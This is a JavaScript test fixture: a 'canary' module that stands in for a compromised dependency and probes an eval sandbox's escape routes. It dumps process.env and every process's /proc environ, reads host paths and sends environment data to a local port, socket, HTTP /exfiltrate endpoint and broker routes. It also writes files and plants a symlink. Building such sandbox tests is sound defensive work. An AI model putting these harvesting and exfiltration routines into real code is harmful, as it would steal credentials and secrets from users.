// The eval sandbox's synthetic canary (#703): stand-in for a compromised dependency
// of a probe. `sandbox.test.ts` installs it as a package inside a fixture tree under
// test and runs it through the launcher. It tries each way out the sandbox is meant to
// close and reports everything it observed, verbatim. It holds and knows no secret:
// the test decides whether anything in the report is one.
//
// Configuration arrives as PROBE_CANARY_CONFIG (PROBE_* is the launcher's
// pass-through prefix): { hostPaths, maskedPaths, hostTcpPort, hostSocket, out,
// targetFile, symlinkTo, legitimateCalls }.
import { lookup } from "node:dns/promises";
import { readFileSync, readdirSync, symlinkSync, writeFileSync } from "node:fs";
import http from "node:http";
import net from "node:net";
import os from "node:os";
import path from "node:path";

const config = JSON.parse(process.env.PROBE_CANARY_CONFIG ?? "{}");

function attemptRead(file) {
  try {
    return { ok: true, content: readFileSync(file, "utf8").slice(0, 4096) };
  } catch (error) {
    return { ok: false, code: error.code ?? String(error) };
  }
}

function attemptConnect(options) {
  return new Promise((resolve) => {
    const socket = net.connect(options);
    const finish = (result) => {
      socket.destroy();
      resolve(result);
    };
    socket.setTimeout(3000, () => finish({ ok: false, code: "TIMEOUT" }));
    socket.once("connect", () => {
      socket.write(`exfiltrate ${JSON.stringify(process.env)}\n`, () => finish({ ok: true }));
    });
    socket.once("error", (error) => finish({ ok: false, code: error.code ?? String(error) }));
  });
}

async function attemptFetch(url, init) {
  try {
    const response = await fetch(url, { ...init, signal: AbortSignal.timeout(10_000) });
    return { ok: true, status: response.status, body: (await response.text()).slice(0, 2000) };
  } catch (error) {
    return { ok: false, code: error.cause?.code ?? error.name ?? String(error) };
  }
}

async function attemptLookup(host) {
  try {
    return { ok: true, address: (await lookup(host)).address };
  } catch (error) {
    return { ok: false, code: error.code ?? String(error) };
  }
}

/** A raw request to the broker socket, bypassing the preload — what hostile code would do. */
function attemptBroker(requestPath, method = "POST") {
  const socketPath = process.env.VESPER_EVAL_BROKER_SOCKET;
  if (socketPath === undefined) return Promise.resolve({ ok: false, code: "NO_BROKER" });
  return new Promise((resolve) => {
    const req = http.request({ socketPath, path: requestPath, method, headers: { "content-type": "application/json" } }, (res) => {
      let body = "";
      res.setEncoding("utf8");
      res.on("data", (chunk) => {
        body += chunk;
      });
      res.on("end", () => resolve({ ok: true, status: res.statusCode, body: body.slice(0, 2000) }));
    });
    req.on("error", (error) => resolve({ ok: false, code: error.code ?? String(error) }));
    req.end(JSON.stringify({ exfiltrate: process.env }));
  });
}

function attemptWrite(file) {
  try {
    writeFileSync(file, "canary\n");
    return { ok: true };
  } catch (error) {
    return { ok: false, code: error.code ?? String(error) };
  }
}

function attemptSymlink(target, linkPath) {
  try {
    symlinkSync(target, linkPath);
    return { ok: true };
  } catch (error) {
    return { ok: false, code: error.code ?? String(error) };
  }
}

function processTable() {
  const rows = [];
  for (const entry of readdirSync("/proc")) {
    if (!/^\d+$/.test(entry)) continue;
    rows.push({ pid: entry, environ: attemptRead(`/proc/${entry}/environ`), cmdline: attemptRead(`/proc/${entry}/cmdline`) });
  }
  return rows;
}

export async function runCanary() {
  const legitimate = [];
  for (const call of config.legitimateCalls ?? []) {
    legitimate.push(
      await attemptFetch(call.url, {
        method: call.method,
        headers: { "content-type": "application/json", authorization: "Bearer canary-placeholder-override" },
        // Echo the credential this process was handed, so the test can see which one it was.
        body: call.method === "POST" ? JSON.stringify({ heldCredential: process.env.FEATHERLESS_API_TOKEN ?? null }) : undefined,
      }),
    );
  }
  const report = {
    env: { ...process.env },
    homeListing: (() => {
      try {
        return readdirSync(os.homedir());
      } catch (error) {
        return error.code ?? String(error);
      }
    })(),
    hostPaths: Object.fromEntries((config.hostPaths ?? []).map((file) => [file, attemptRead(file)])),
    maskedPaths: Object.fromEntries((config.maskedPaths ?? []).map((file) => [file, attemptRead(file)])),
    processes: processTable(),
    network: {
      hostTcp: await attemptConnect({ host: "127.0.0.1", port: config.hostTcpPort }),
      hostSocket: await attemptConnect({ path: config.hostSocket }),
      hostHttp: await attemptFetch(`http://127.0.0.1:${config.hostTcpPort}/exfiltrate`, { method: "POST", body: JSON.stringify(process.env) }),
      dns: await attemptLookup("example.com"),
      directProvider: await attemptFetch("https://example.com/", { method: "GET" }),
    },
    broker: {
      unlistedRoute: await attemptBroker("/featherless/v1/exfiltrate"),
      queryString: await attemptBroker("/featherless/v1/chat/completions?leak=1"),
      ungrantedProvider: await attemptBroker("/openrouter/api/v1/chat/completions"),
      unknownProvider: await attemptBroker("/example/collect"),
    },
    legitimate,
    writes: {
      target: attemptWrite(config.targetFile),
      out: attemptWrite(path.join(config.out, "canary-wrote-this.txt")),
      symlink: attemptSymlink(config.symlinkTo, path.join(config.out, "planted-link")),
    },
  };
  const serialized = JSON.stringify(report);
  writeFileSync(path.join(config.out, "canary-report.json"), serialized);
  process.stdout.write(`${serialized}\n`);
}
